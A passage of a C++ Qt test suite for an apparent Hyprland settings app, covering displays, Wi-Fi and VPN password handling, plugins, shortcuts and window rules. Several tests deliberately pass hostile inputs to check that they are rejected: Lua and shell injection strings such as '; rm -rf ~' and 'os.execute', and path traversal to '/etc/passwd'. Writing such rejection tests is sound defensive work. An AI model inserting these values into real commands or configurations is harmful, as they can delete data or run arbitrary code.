        QVERIFY(readText(store.managedLuaPath()).contains(R"(mirror = "desc:Dell U2723QE 1")"));
        QVERIFY(store.act("monitors.apply", {QVariantMap{{"desc:LG TV", QVariantMap{{"mode", "preferred"}, {"mirror", "desc:LG TV"}}}}})
                    .contains("itself"));

        // Undoing a change with null forgets the display under every name.
        QCOMPARE(store.act("monitors.restore", {QVariantMap{{"desc:LG TV", QVariant()}}}), QString());
        QVERIFY(!readText(store.managedLuaPath()).contains("LG TV"));
    }

    void workspacesMoveToTheirDisplay() {
        QTemporaryDir dir;
        FakeSystem sys;
        sys.answer("hyprctl -j monitors all", R"([{"name":"DP-1","description":"Dell U2723QE 1"},{"name":"HDMI-A-1","description":"LG TV"}])");
        sys.answer("hyprctl -j activeworkspace", R"({"id":2})");
        sys.answer("hyprctl -j workspaces", R"([{"id":2,"monitor":"DP-1"},{"id":6,"monitor":"DP-1"},{"id":7,"monitor":"HDMI-A-1"}])");
        Store store(pathsIn(dir), sys.exec());
        QCOMPARE(store.act("monitors.workspaces", {QVariantMap{{"6", "desc:LG TV"}, {"7", "desc:LG TV"}}}), QString());
        QVERIFY(readText(store.managedLuaPath()).contains(R"(hl.workspace_rule({ workspace = "6", monitor = "desc:LG TV", default = true }))"));
        const QString calls = sys.calls.join('\n');
        QVERIFY(calls.contains(R"(hl.dsp.workspace.move({ workspace = "6", monitor = "desc:LG TV" }))"));
        QVERIFY(!calls.contains(R"(workspace = "7", monitor)"));
        QVERIFY(calls.contains(R"(hl.dsp.focus({ workspace = "2" }))"));
        QVERIFY(store.act("monitors.workspaces", {QVariantMap{{"11", "desc:LG TV"}}}).contains("1 to 10"));
        // Restore Defaults for Displays forgets layout, workspaces, and the
        // main display together.
        QCOMPARE(store.act("monitors.primary", {"desc:LG TV"}), QString());
        QCOMPARE(store.act("monitor.apply", {"desc:LG TV", QVariantMap{{"mode", "preferred"}, {"position", "0x0"}}}), QString());
        QCOMPARE(store.resetPane("displays"), QString());
        QVERIFY(!readText(store.managedLuaPath()).contains("hl.monitor"));
        QVERIFY(!readText(store.managedLuaPath()).contains("default_monitor"));
        QVERIFY(!readText(store.managedLuaPath()).contains("workspace_rule"));
        QCOMPARE(store.act("monitors.workspaces", {QVariantMap{{"6", "desc:LG TV"}, {"7", "desc:LG TV"}}}), QString());
        QCOMPARE(store.act("monitors.workspaces", {QVariantMap{{"6", QString()}, {"7", QString()}}}), QString());
        QVERIFY(!readText(store.managedLuaPath()).contains("workspace_rule"));
    }

    void identifyMovesEachNumberToItsDisplay() {
        QTemporaryDir dir;
        FakeSystem sys;
        Store store(pathsIn(dir), sys.exec());
        QVERIFY(store.act("monitors.identify", {"DP-1\"); os.execute(\"x"}).contains("Unknown display"));
        QCOMPARE(store.act("monitors.identify", {"HDMI-A.1"}), QString());
        const QString calls = sys.calls.join('\n');
        // Hyprland matches the whole title, which Qt ends with " — Settings".
        QVERIFY(calls.contains(R"(hl.dsp.window.move({ monitor = "HDMI-A.1", window = "title:^omasettings-identify-HDMI-A\\.1( .*)?$" }))"));
        QVERIFY(calls.contains(R"(hl.dsp.window.fullscreen({ mode = "fullscreen", action = "set", window = "title:^omasettings-identify-HDMI-A\\.1( .*)?$" }))"));
        QVERIFY(!readText(store.managedLuaPath()).contains("HDMI"));
    }

    void draggedDisplaysSnapEdgeToEdge() {
        const QRect a(0, 0, 2560, 1440), b(2560, 0, 1920, 1080);
        // Dropped near the right edge: snaps to it, tops lined up.
        QCOMPARE(Layout::place({a, b}, 1, QPoint(2575, 12), 40), (QList<QPoint>{{0, 0}, {2560, 0}}));
        // Dropped on top of the other: pushed out to the nearest side.
        QCOMPARE(Layout::place({a, b}, 1, QPoint(2000, 100), 40), (QList<QPoint>{{0, 0}, {2560, 100}}));
        // Dropped far away: brought back against the nearest edge.
        QCOMPARE(Layout::place({a, b}, 1, QPoint(500, 3000), 40), (QList<QPoint>{{0, 0}, {500, 1440}}));
        // Dropped left of the first: everything shifts to start at 0,0.
        QCOMPARE(Layout::place({a, b}, 1, QPoint(-1930, 0), 40), (QList<QPoint>{{1920, 0}, {0, 0}}));
        // One display always sits at 0,0.
        QCOMPARE(Layout::place({a}, 0, QPoint(300, 300), 40), (QList<QPoint>{{0, 0}}));
    }

    void wifiAndVpnPasswordsNeverGoInArguments() {
        QTemporaryDir dir;
        FakeSystem sys;
        sys.answer("nmcli -t -f SSID,SECURITY device wifi list --rescan no", "Cafe:WPA2\nHome\\:5G:WPA3\n");
        sys.answer("nmcli connection add type wifi con-name Cafe ssid Cafe wifi-sec.key-mgmt wpa-psk",
                   "Connection 'Cafe' (11111111-2222-3333-4444-555555555555) successfully added.\n");
        Store store(pathsIn(dir), sys.exec(), sys.secretWriter());
        const QString password = R"(  my "pass" \word  )";
        QCOMPARE(store.act("wifi.connect", {"Cafe", password}), QString());
        // Saved as typed, and not through nmcli at all: not in its
        // arguments, not on its standard input, not in its editor.
        QCOMPARE(sys.secrets, QStringList{"11111111-2222-3333-4444-555555555555 802-11-wireless-security psk " + password});
        QVERIFY(sys.calls.contains("nmcli --wait 30 connection up uuid 11111111-2222-3333-4444-555555555555"));
        for (const QString &call : sys.calls) {
            QVERIFY2(!call.contains("pass"), qPrintable(call));
            QVERIFY2(!call.contains("connection edit"), qPrintable(call));
        }
        QVERIFY(sys.inputs.isEmpty());

        // A network secured with WPA3 alone is joined with SAE; one that
        // fails is not left behind as a saved profile.
        sys.answer("nmcli connection add type wifi con-name Home:5G ssid Home:5G wifi-sec.key-mgmt sae",
                   "Connection 'Home:5G' (66666666-2222-3333-4444-555555555555) successfully added.\n");
        sys.answer("nmcli --wait 30 connection up uuid 66666666-2222-3333-4444-555555555555", "Error: Secrets were required", 4);
        QVERIFY(!store.act("wifi.connect", {"Home:5G", "wrong-password"}).isEmpty());
        QVERIFY(sys.calls.contains("nmcli connection delete uuid 66666666-2222-3333-4444-555555555555"));
        QVERIFY(store.act("wifi.connect", {"Cafe", "tab\there!"}).contains("line breaks"));

        // VPN: the user name in vpn.data, the password never near nmcli.
        const QString vpn = "aaaaaaaa-bbbb-cccc-dddd-eeeeeeeeeeee";
        QCOMPARE(store.act("vpn.credentials", {vpn, "me", "s3cret pass"}), QString());
        QCOMPARE(sys.secrets.last(), vpn + " vpn password s3cret pass");
        for (const QString &call : sys.calls) {
            QVERIFY2(!call.contains("s3cret"), qPrintable(call));
            QVERIFY2(!call.contains("connection edit"), qPrintable(call));
        }
        QVERIFY(sys.inputs.isEmpty());
    }

    void passwordsAnEarlierVersionLeftInNmcliHistoryAreRemoved() {
        QTemporaryDir dir;
        const QString path = dir.path() + "/nmcli-history";
        writeText(path, "[11111111-2222-3333-4444-555555555555]\n"
                        "0=set 802-11-wireless-security.psk\n1=wifi pass\n2=save persistent\n3=quit\n"
                        "4=set ipv4.method auto\n5=set wifi-sec.psk inline pass\n"
                        "\n[aaaaaaaa-bbbb-cccc-dddd-eeeeeeeeeeee]\n"
                        "0=set vpn.data password-flags=0\n1=set vpn.secrets\n2=password=vpn pass\n3=save persistent\n");
        QFile::setPermissions(path, QFileDevice::ReadOwner | QFileDevice::WriteOwner | QFileDevice::ReadGroup | QFileDevice::ReadOther);
        QVERIFY(scrubNmcliHistory(path));
        QCOMPARE(readText(path), QString("[11111111-2222-3333-4444-555555555555]\n"
                                         "2=save persistent\n3=quit\n"
                                         "4=set ipv4.method auto\n"
                                         "\n[aaaaaaaa-bbbb-cccc-dddd-eeeeeeeeeeee]\n"
                                         "0=set vpn.data password-flags=0\n3=save persistent\n"));
        QCOMPARE(QFile::permissions(path) & (QFileDevice::ReadGroup | QFileDevice::ReadOther), QFileDevice::Permissions());
        // Nothing left to take out: the file is left alone.
        QVERIFY(!scrubNmcliHistory(path));
        QVERIFY(!scrubNmcliHistory(dir.path() + "/missing"));
    }

    void secretErrorsNeverShowThePassword() {
        QTemporaryDir dir;
        FakeSystem sys;
        sys.secretError = "failed to set 'password' property: 'hunter22' is invalid";
        Store store(pathsIn(dir), sys.exec(), sys.secretWriter());
        const QString error = store.act("vpn.credentials", {"aaaaaaaa-bbbb-cccc-dddd-eeeeeeeeeeee", "me", "hunter22"});
        QVERIFY(error.contains("is invalid"));
        QVERIFY(!error.contains("hunter22"));
    }

    void actionsRejectUnsafeArguments() {
        QTemporaryDir dir;
        FakeSystem sys;
        Store store(pathsIn(dir), sys.exec());
        QVERIFY(store.act("bluetooth.connect", {"; reboot"}).contains("Unknown device"));
        QVERIFY(store.act("monitor.apply", {"DP-1;x", QVariantMap{}}).contains("Unknown display"));
        QVERIFY(store.act("launch", {"rm"}).contains("Unknown command"));
        QVERIFY(store.act("background.set", {"/etc/passwd"}).contains("not in the current theme"));
        QVERIFY(store.act("edit", {"/etc/passwd"}).contains("Unknown file"));
        QVERIFY(store.act("edit", {"../../etc/passwd"}).contains("Unknown file"));
    }

    void configFilesListWhereEachPagesFileIs() {
        QTemporaryDir dir;
        FakeSystem sys;
        const Paths paths = pathsIn(dir);
        writeText(paths.config + "/hypr/bindings.lua", "-- mine\n");
        writeText(paths.home + "/.gitconfig", "[user]\n");
        Store store(paths, sys.exec());
        QHash<QString, QVariantMap> byKey;
        for (const QVariant &v : store.list("configFiles").toList())
            byKey.insert(v.toMap().value("key").toString(), v.toMap());
        // Every key a page names is in the table.
        for (const QString &key : QStringList{"bindings", "input", "looknfeel", "monitors", "hyprsunset", "autostart", "hyprland",
                                   "managed", "shell", "shelltoml", "menu", "screensaver", "about", "mimeapps",
                                   "terminals", "fontconfig", "alacritty", "kitty", "ghostty", "foot", "gitconfig",
                                   "xcompose"})
            QVERIFY2(byKey.contains(key), qPrintable(key));
        QCOMPARE(byKey["bindings"].value("name").toString(), QString("bindings.lua"));
        QVERIFY(byKey["bindings"].value("exists").toBool());
        QVERIFY(!byKey["input"].value("exists").toBool());
        // Files under ~ are shown that way; ~/.config may live elsewhere.
        QCOMPARE(byKey["gitconfig"].value("path").toString(), QString("~/.gitconfig"));
        QVERIFY(byKey["gitconfig"].value("exists").toBool());
        QCOMPARE(byKey["menu"].value("path").toString(), paths.config + "/omarchy/extensions/omarchy-menu.jsonc");
        QCOMPARE(store.configFilePath("xcompose"), paths.home + "/.XCompose");
        // Git's XDG file counts only when there is no ~/.gitconfig.
        writeText(paths.config + "/git/config", "[user]\n");
        QCOMPARE(store.configFilePath("gitconfig"), paths.home + "/.gitconfig");
        QVERIFY(QFile::remove(paths.home + "/.gitconfig"));
        QCOMPARE(store.configFilePath("gitconfig"), paths.config + "/git/config");
        QVERIFY(store.configFilePath("nope").isEmpty());
    }

    // ---- Hidden Wi-Fi, VPN, plugins, the bar ----------------------------------------
    void hiddenNetworksAreJoinedByName() {
        QTemporaryDir dir;
        FakeSystem sys;
        sys.answer("nmcli connection add type wifi con-name Secret Lab ssid Secret Lab wifi-sec.key-mgmt wpa-psk 802-11-wireless.hidden yes",
                   "Connection 'Secret Lab' (77777777-2222-3333-4444-555555555555) successfully added.\n");
        Store store(pathsIn(dir), sys.exec(), sys.secretWriter());
        QCOMPARE(store.act("wifi.connectHidden", {"Secret Lab", "hunter22"}), QString());
        QCOMPARE(sys.secrets, QStringList{"77777777-2222-3333-4444-555555555555 802-11-wireless-security psk hunter22"});
        QVERIFY(sys.calls.contains("nmcli --wait 30 connection up uuid 77777777-2222-3333-4444-555555555555"));
        QVERIFY(!sys.calls.join('\n').contains("hunter22"));
        QCOMPARE(store.act("wifi.connectHidden", {"Open Lab", ""}), QString());
        QVERIFY(sys.calls.contains("nmcli --wait 30 device wifi connect Open Lab hidden yes"));
        QVERIFY(store.act("wifi.connectHidden", {"", ""}).contains("1 to 32"));
        QVERIFY(store.act("wifi.connectHidden", {QString(33, 'x'), ""}).contains("1 to 32"));
    }

    void vpnConnectionsAreListedAndChecked() {
        QTemporaryDir dir;
        FakeSystem sys;
        const QString uuid = "0b1c2d3e-4f50-6172-8394-a5b6c7d8e9f0";
        sys.answer("nmcli -t -f NAME,UUID,TYPE,DEVICE,ACTIVE connection show",
                   ("Home:x:802-11-wireless:wlan0:yes\nwork-wg:" + uuid + ":wireguard:work-wg:yes\n"
                    "Office:11111111-2222-3333-4444-555555555555:vpn::no\n").toUtf8());
        sys.answer("nmcli -g vpn.service-type connection show uuid 11111111-2222-3333-4444-555555555555",
                   "org.freedesktop.NetworkManager.openvpn");
        Store store(pathsIn(dir), sys.exec(), sys.secretWriter());
        const QVariantList c = store.list("vpn").toMap().value("connections").toList();
        QCOMPARE(c.size(), 2);
        QCOMPARE(c[0].toMap().value("kind").toString(), QString("wireguard"));
        QVERIFY(c[0].toMap().value("active").toBool());
        QCOMPARE(c[1].toMap().value("kind").toString(), QString("openvpn"));

        QCOMPARE(store.act("vpn.connect", {uuid}), QString());
        QVERIFY(sys.calls.contains("nmcli --wait 30 connection up uuid " + uuid));
        QVERIFY(store.act("vpn.delete", {"; rm -rf ~"}).contains("Unknown VPN"));
        QCOMPARE(store.act("vpn.credentials", {uuid, "me", "pw"}), QString());
        QVERIFY(sys.calls.contains("nmcli connection modify uuid " + uuid + " +vpn.data username=me"));
        QVERIFY(sys.calls.contains("nmcli connection modify uuid " + uuid + " +vpn.data password-flags=0"));
        QCOMPARE(sys.secrets, QStringList{uuid + " vpn password pw"});
        QVERIFY(store.act("vpn.credentials", {uuid, "a,b", ""}).contains("commas"));
    }

    void vpnImportsThePickedFile() {
        QTemporaryDir dir;
        FakeSystem sys;
        const QString conf = dir.path() + "/work.conf";
        writeText(conf, "[Interface]\n");
        sys.answers.insert("omarchy-file-select --title Choose a VPN configuration --extensions conf",
                           ProcResult{true, 0, conf.toUtf8() + "\n", {}});
        Store store(pathsIn(dir), sys.exec());
        QCOMPARE(store.act("vpn.import", {"wireguard"}), QString());
        QVERIFY(sys.calls.contains("nmcli connection import type wireguard file " + conf));
        // Closing the chooser without a file is not an error, and imports nothing.
        sys.calls.clear();
        sys.answers.insert("omarchy-file-select --title Choose a VPN configuration --extensions ovpn conf", ProcResult{true, 1, {}, {}});
        QCOMPARE(store.act("vpn.import", {"openvpn"}), QString());
        QVERIFY(!sys.calls.join("|").contains("connection import"));
        QVERIFY(store.act("vpn.import", {"pptp"}).contains("Unknown VPN type"));
    }

    void pluginActionsGoThroughOmarchy() {
        QTemporaryDir dir;
        FakeSystem sys;
        Store store(pathsIn(dir), sys.exec());
        QCOMPARE(store.act("plugin.disable", {"omarchy.weather"}), QString());
        QVERIFY(sys.calls.contains("omarchy-plugin-disable omarchy.weather"));
        QCOMPARE(store.act("plugin.update", {"someone.thing"}), QString());
        QVERIFY(sys.calls.contains("omarchy-plugin-update someone.thing --yes"));
        QVERIFY(store.act("plugin.remove", {"../../etc"}).contains("Unknown plugin"));
        QVERIFY(store.act("plugin.add", {"file:///etc"}).contains("git URL"));
        QCOMPARE(store.act("plugin.add", {"https://github.com/someone/plugin"}), QString());
        QVERIFY(sys.calls.contains("omarchy-plugin-add https://github.com/someone/plugin --enable --yes"));
    }

    void pluginsReadTheirManifests() {
        QTemporaryDir dir;
        FakeSystem sys;
        writeText(dir.path() + "/config/omarchy/plugins/me.clock/manifest.json",
                  R"({"id":"me.clock","version":"2.1.0","description":"A clock"})");
        QDir().mkpath(dir.path() + "/config/omarchy/plugins/me.clock/.git");
        sys.answer("omarchy-plugin-list --json",
                   R"([{"id":"me.clock","name":"Clock","kinds":["bar-widget"],"enabled":true,"firstParty":false}])");
        Store store(pathsIn(dir), sys.exec());
        const QVariantMap p = store.list("plugins").toList().value(0).toMap();
        QCOMPARE(p.value("version").toString(), QString("2.1.0"));
        QCOMPARE(p.value("description").toString(), QString("A clock"));
        QVERIFY(p.value("git").toBool());
        QVERIFY(p.value("removable").toBool());
    }

    void barLayoutListsSectionsAndWhatIsLeft() {
        QTemporaryDir dir;
        FakeSystem sys;
        writeText(dir.path() + "/config/omarchy/shell.json",
                  R"({"bar":{"layout":{"left":["omarchy.workspaces"],"right":[{"id":"omarchy.audio"},{"id":"omarchy.network"}]}}})");
        sys.answer("omarchy-plugin-list --json",
                   R"([{"id":"omarchy.audio","name":"Audio","kinds":["bar-widget"]},{"id":"omarchy.weather","name":"Weather","kinds":["bar-widget"]},{"id":"omarchy.osd","name":"OSD","kinds":["service"]}])");
        Store store(pathsIn(dir), sys.exec());
        const QVariantMap bar = store.list("bar").toMap();
        const QVariantList right = bar.value("sections").toMap().value("right").toList();
        QCOMPARE(right.size(), 2);
        QCOMPARE(right[0].toMap().value("name").toString(), QString("Audio"));
        QCOMPARE(right[1].toMap().value("index").toInt(), 1);
        QCOMPARE(bar.value("sections").toMap().value("left").toList().value(0).toMap().value("id").toString(), QString("omarchy.workspaces"));
        const QVariantList available = bar.value("available").toList();
        QCOMPARE(available.size(), 1);
        QCOMPARE(available[0].toMap().value("id").toString(), QString("omarchy.weather"));
    }

    void barChangesUseTheShellsCommands() {
        QTemporaryDir dir;
        FakeSystem sys;
        Store store(pathsIn(dir), sys.exec());
        QCOMPARE(store.act("bar.move", {"omarchy.audio", "right", 2, "left", 0}), QString());
        QVERIFY(sys.calls.contains("omarchy-bar move omarchy.audio --from-section right --from-index 2 --section left --index 0"));
        QCOMPARE(store.act("bar.add", {"omarchy.weather", "centerEnd"}), QString());
        QVERIFY(sys.calls.contains("omarchy-plugin-enable omarchy.weather --section centerEnd"));
        QCOMPARE(store.act("bar.remove", {"omarchy.weather"}), QString());
        QVERIFY(sys.calls.contains("omarchy-plugin-disable omarchy.weather"));
        QVERIFY(store.act("bar.move", {"omarchy.audio", "right", 0, "middle", 0}).contains("section"));
    }

    // ---- Shortcuts, login items, window rules, Night Shift, and the rest -------
    void keysAreWrittenOneWay() {
        QCOMPARE(Store::normalizeKeys("shift + super + r"), QString("SUPER + SHIFT + R"));
        QCOMPARE(Store::normalizeKeys("ALT+CTRL+comma"), QString("SUPER + CTRL + ALT + COMMA").mid(8));
        QCOMPARE(Store::normalizeKeys("SUPER + code:20"), QString("SUPER + code:20"));
        QVERIFY(Hypr::validKeys("SUPER + code:20"));
        QVERIFY(!Hypr::validKeys("SUPER + R\"); os.execute(\"x"));
    }

    void shortcutsLoginItemsAndRulesRender() {
        QJsonObject state{
            {"bindings", QJsonArray{QJsonObject{{"keys", "SUPER + E"}, {"description", "Files"}, {"kind", "launch"}, {"value", "org.gnome.Nautilus.desktop"}},
                                    QJsonObject{{"keys", "SUPER + R"}, {"description", "Say \"hi\""}, {"kind", "command"}, {"value", "notify-send hi"}},
                                    QJsonObject{{"keys", "bad keys!"}, {"kind", "command"}, {"value", "x"}},
                                    QJsonObject{{"keys", "SUPER + Z"}, {"kind", "lua"}, {"value", "os.exit()"}}}},
            {"unbinds", QJsonArray{"SUPER + F", "rm -rf"}},
            {"autostart", QJsonArray{QJsonObject{{"command", "syncthing"}}, QJsonObject{{"command", "a\nb"}}}},
            {"windowRules", QJsonArray{QJsonObject{{"class", "^(mpv)$"}, {"float", true}, {"workspace", "3"}, {"width", 800}, {"height", 600}, {"opacity", 0.9}},
                                       QJsonObject{{"class", "x"}, {"workspace", "3; os.exit()"}}}},
            {"nightShift", QJsonObject{{"schedule", true}}}};
        const QString lua = Hypr::renderLua(state);
        QVERIFY(lua.contains(R"(hl.unbind("SUPER + F"))"));
        QVERIFY(!lua.contains("rm -rf"));
        QVERIFY(lua.contains(R"(o.rebind("SUPER + E", "Files", { launch = "org.gnome.Nautilus.desktop" }))"));
        QVERIFY(lua.contains("o.rebind(\"SUPER + R\", \"Say \\\"hi\\\"\", \"notify-send hi\")"));
        QVERIFY(!lua.contains("bad keys") && !lua.contains("os.exit"));
        QVERIFY(lua.contains(R"(o.launch_on_start("syncthing"))"));
        QVERIFY(lua.contains(R"(o.launch_on_start("hyprsunset"))"));
        QVERIFY(!lua.contains("a\\nb"));
        QVERIFY(lua.contains(R"(o.window({ class = "^(mpv)$" }, { float = true, workspace = "3", opacity = "0.90", size = { 800, 600 } }))"));
        QCOMPARE(lua.count("o.window("), 1);
    }

    void shortcutActionsKeepOneEntryPerKeys() {
        QTemporaryDir dir;
        FakeSystem sys;
        Store store(pathsIn(dir), sys.exec());
        QCOMPARE(store.act("shortcut.disable", {"super + e"}), QString());
        QCOMPARE(store.act("shortcut.add", {"SUPER + E", "Files", "launch", "nautilus.desktop"}), QString());
        QCOMPARE(store.act("shortcut.add", {"super+e", "Editor", "command", "zeditor"}), QString());
        const QJsonObject state = store.managedState();
        QCOMPARE(state.value("bindings").toArray().size(), 1);
        QCOMPARE(state.value("bindings").toArray()[0].toObject().value("description").toString(), QString("Editor"));
        // Adding a shortcut on keys that were turned off turns them back on.
        QCOMPARE(state.value("unbinds").toArray().size(), 0);
        QVERIFY(store.act("shortcut.add", {"E", "Typing breaker", "command", "x"}).contains("stops typing"));
        QVERIFY(store.act("shortcut.add", {"SHIFT + code:20", "Typing breaker", "command", "x"}).contains("stops typing"));
        QCOMPARE(store.act("shortcut.add", {"F9", "Function key", "command", "x"}), QString());
        QCOMPARE(store.act("shortcut.remove", {"F9"}), QString());
        QVERIFY(store.act("shortcut.add", {"SUPER + E", "", "lua", "x"}).contains("Choose what"));
        QCOMPARE(store.act("shortcut.remove", {"SUPER + E"}), QString());
        QCOMPARE(store.managedState().value("bindings").toArray().size(), 0);
    }

    void loginItemsAndRulesAreManaged() {
        QTemporaryDir dir;
        FakeSystem sys;
        Store store(pathsIn(dir), sys.exec());
        QCOMPARE(store.act("autostart.add", {"syncthing", "Syncthing"}), QString());
        QCOMPARE(store.act("autostart.add", {"syncthing", "Again"}), QString());
        QCOMPARE(store.managedState().value("autostart").toArray().size(), 1);
        QVERIFY(store.act("autostart.add", {"  ", ""}).contains("Enter a command"));
        QCOMPARE(store.act("rule.add", {QVariantMap{{"class", "^(mpv)$"}, {"float", true}}}), QString());
        QVERIFY(store.act("rule.add", {QVariantMap{{"float", true}}}).contains("Choose an app"));
        QVERIFY(store.act("rule.remove", {5}).contains("gone"));
        QCOMPARE(store.act("rule.remove", {0}), QString());
        QCOMPARE(store.act("autostart.remove", {"syncthing"}), QString());
        QVERIFY(!readText(store.managedLuaPath()).contains("syncthing"));
    }

    void panesAndPagesCanBeFoundFromTheMenuSearch() {
        QTemporaryDir dir;
        FakeSystem sys;
        const QString menu = dir.path() + "/config/omarchy/extensions/omarchy-menu.jsonc";
        writeText(menu, "{\n  \"mine\": {\"label\":\"Mine\",\"action\":\"true\"},\n}\n");
        Store store(pathsIn(dir), sys.exec());
        QCOMPARE(store.act("menu.searchEntries", {QVariantList{}, "Settings"}), QString());
        QVERIFY(!store.list("menuSearch").toMap().value("on").toBool());

        const QVariantList entries{
            QVariantMap{{"id", "vpn"}, {"target", "vpn"}, {"icon", "x"}, {"label", "VPN"},
                        {"searchTerms", QVariantList{"vpn wireguard", "  "}}},
            QVariantMap{{"id", "general"}, {"target", "general"}, {"icon", "g"}, {"label", "Allgemein"}},
            QVariantMap{{"id", "general.datetime"}, {"target", "general/datetime"}, {"label", "Datum \"& Uhrzeit\""},
                        {"searchTerms", QVariantList{"Date & Time"}}},
        };
        auto parses = [](const QString &text) {
            QJsonParseError error;
            QJsonDocument::fromJson(text.split('\n').filter(QRegularExpression("^(?!\\s*//)")).join('\n').replace(",\n}", "\n}").toUtf8(), &error);
            return error.error == QJsonParseError::NoError;
        };

        // With Settings not in the menu, the pages are hidden but searchable.
        QCOMPARE(store.act("menu.searchEntries", {entries, "Einstellungen"}), QString());
        QString text = readText(menu);
        QVERIFY(store.list("menuSearch").toMap().value("on").toBool());
        QVERIFY(text.contains("\"mine\": {\"label\":\"Mine\",\"action\":\"true\"}"));
        QVERIFY(text.contains("\"omasettings-search\": {\"icon\":\"\U000F062E\",\"label\":\"Einstellungen\",\"when\":\"false\"}"));
        QVERIFY(text.contains("\"omasettings-search.general.datetime\": {\"action\":\"omasettings open general/datetime\",\"icon\":\"\",\"label\":\"Datum \\\"& Uhrzeit\\\"\",\"searchTerms\":[\"Date & Time\"]}"));
        QVERIFY(text.contains("\"omasettings-search.vpn\": {\"action\":\"omasettings open vpn\",\"icon\":\"x\",\"label\":\"VPN\",\"searchTerms\":[\"vpn wireguard\"]}"));
        // A pane with pages is a submenu, with the pane itself first.
        QVERIFY(text.contains("\"omasettings-search.general\": {\"icon\":\"g\",\"label\":\"Allgemein\",\"searchTerms\":[]}"));
        QVERIFY(text.contains("\"omasettings-search.general-pane\": {\"action\":\"omasettings open general\",\"icon\":\"g\",\"label\":\"Allgemein\",\"parent\":\"omasettings-search.general\"}"));
        QVERIFY(parses(text));

        // At the top, the group is Settings' entry: browsable, and the
        // plain launcher is hidden while it stands in for it.
        QCOMPARE(store.write("integration.menuPlace", "top"), QString());
        text = readText(menu);
        QCOMPARE(store.read("integration.menuPlace").toString(), QString("top"));
        QVERIFY(text.contains("\"omasettings-search\": {\"icon\":\"\U000F062E\",\"label\":\"Einstellungen\"}"));
        // The app itself is in Apps, so the submenu holds only the pages.
        QVERIFY(!text.contains("omasettings-search.open"));
        QVERIFY(text.contains("\"omasettings\": {\"icon\":\"\U000F062E\",\"label\":\"Settings\",\"description\":\"Change how this computer looks and works\",\"action\":\"omasettings\",\"when\":\"false\"},"));
        QVERIFY(parses(text));

        // Under Setup, it takes Setup › Settings app's place.
        QCOMPARE(store.write("integration.menuPlace", "setup"), QString());
        text = readText(menu);
        QCOMPARE(store.read("integration.menuPlace").toString(), QString("setup"));
        QVERIFY(text.contains("\"omasettings-search\": {\"icon\":\"\U000F062E\",\"label\":\"Einstellungen\",\"parent\":\"setup\"}"));
        QVERIFY(text.contains("\"setup.omasettings\": {\"icon\":\"\U000F062E\",\"label\":\"Settings app\",\"action\":\"omasettings\",\"when\":\"false\"},"));
        QVERIFY(!text.contains("\"omasettings\":"));
        QVERIFY(parses(text));
        // Your Items lists neither the pages nor the launcher as hidden.
        for (const QVariant &v : store.list("menuCustom").toList()) {
            QVERIFY(!v.toMap().value("id").toString().startsWith("omasettings-search"));
            QVERIFY(!v.toMap().value("hidden").toBool());
        }

        // The same entries again leave the file alone; new ones replace the block.
        const QDateTime written = QFileInfo(menu).lastModified();
        QTest::qWait(20);
        QCOMPARE(store.act("menu.searchEntries", {entries, "Einstellungen"}), QString());
        QCOMPARE(QFileInfo(menu).lastModified(), written);
        QCOMPARE(store.act("menu.searchEntries", {QVariantList{entries[0]}, "Settings"}), QString());
        QCOMPARE(readText(menu).count("omasettings:search begin"), 1);
        QVERIFY(!readText(menu).contains("general"));
        QVERIFY(readText(menu).contains("\"parent\":\"setup\""));

        // Ids and targets go into a shell command, so only plain ones do.
        QVERIFY(!store.act("menu.searchEntries", {QVariantList{QVariantMap{{"id", "x"}, {"target", "vpn; rm -rf ~"}, {"label", "X"}}}, ""}).isEmpty());
        QVERIFY(!store.act("menu.searchEntries", {QVariantList{QVariantMap{{"id", "x\"y"}, {"target", "vpn"}, {"label", "X"}}}, ""}).isEmpty());

        // None takes the block out, from the app or the command line.
        QCOMPARE(store.act("menu.searchEntries", {"[]"}), QString());
        QVERIFY(!readText(menu).contains("omasettings-search"));
        // and Settings' entry launches the app again.
        QVERIFY(readText(menu).contains("\"setup.omasettings\": {\"icon\":\"\U000F062E\",\"label\":\"Settings app\",\"action\":\"omasettings\"},"));
        QVERIFY(!store.list("menuSearch").toMap().value("on").toBool());
    }

    void aRuleCanBeChangedInPlace() {
        QTemporaryDir dir;
        FakeSystem sys;
        Store store(pathsIn(dir), sys.exec());
        QCOMPARE(store.act("rule.add", {QVariantMap{{"class", "^(mpv)$"}, {"float", true}}}), QString());
        QCOMPARE(store.act("rule.add", {QVariantMap{{"class", "^(imv)$"}, {"center", true}}}), QString());
        QCOMPARE(store.act("rule.update", {0, QVariantMap{{"class", "steam"}, {"title", "Steam"}, {"tile", true}}}), QString());
        const QJsonArray rules = store.managedState().value("windowRules").toArray();
        QCOMPARE(rules.size(), 2);
        QCOMPARE(rules[0].toObject().value("class").toString(), QString("steam"));
        QVERIFY(!rules[0].toObject().contains("float"));
        QCOMPARE(rules[1].toObject().value("class").toString(), QString("^(imv)$"));
        const QString lua = readText(store.managedLuaPath());
        QVERIFY(lua.contains(R"(o.window({ class = "steam", title = "Steam" }, { tile = true }))"));
        QVERIFY(!lua.contains("mpv"));
        QVERIFY(store.act("rule.update", {7, QVariantMap{{"class", "x"}, {"float", true}}}).contains("gone"));
        QVERIFY(store.act("rule.update", {0, QVariantMap{{"float", true}}}).contains("Choose an app"));
    }

    void aClassPatternNamesTheAppsItMatches() {
        const QVariantList installed{
            QVariantMap{{"id", "steam"}, {"name", "Steam"}, {"icon", "steam"}, {"wmClass", "steam"}},
            QVariantMap{{"id", "brave-browser"}, {"name", "Brave"}, {"wmClass", "brave-browser"}},
            QVariantMap{{"id", "chromium"}, {"name", "Chromium"}, {"wmClass", "chromium"}},
            QVariantMap{{"id", "hidden"}, {"name", "Hidden"}, {"wmClass", "steamwebhelper"}, {"hidden", true}},
        };
        QCOMPARE(Store::appForPattern(installed, "steam").value("appName").toString(), QString("Steam"));
        QCOMPARE(Store::appForPattern(installed, "^(steam)$").value("appIcon").toString(), QString("steam"));
        // Hyprland matches the whole class, so "steam" isn't steamwebhelper.
        QCOMPARE(Store::appForPattern(installed, "steam.*").value("appName").toString(), QString("Steam"));
        QCOMPARE(Store::appForPattern(installed, "(chromium|brave-browser)").value("appNames").toStringList(),
                 QStringList({"Brave", "Chromium"}));
        QVERIFY(Store::appForPattern(installed, "mpv").isEmpty());
        QVERIFY(Store::appForPattern(installed, "(").isEmpty());
    }

    void omarchysOwnRulesAreListed() {
        QTemporaryDir dir;
        FakeSystem sys;
        writeText(dir.path() + "/omarchy/default/hypr/apps/steam.lua", "o.window(\"steam\", { float = true })\n");
        writeText(dir.path() + "/config/hypr/input.lua", "-- mine\n");
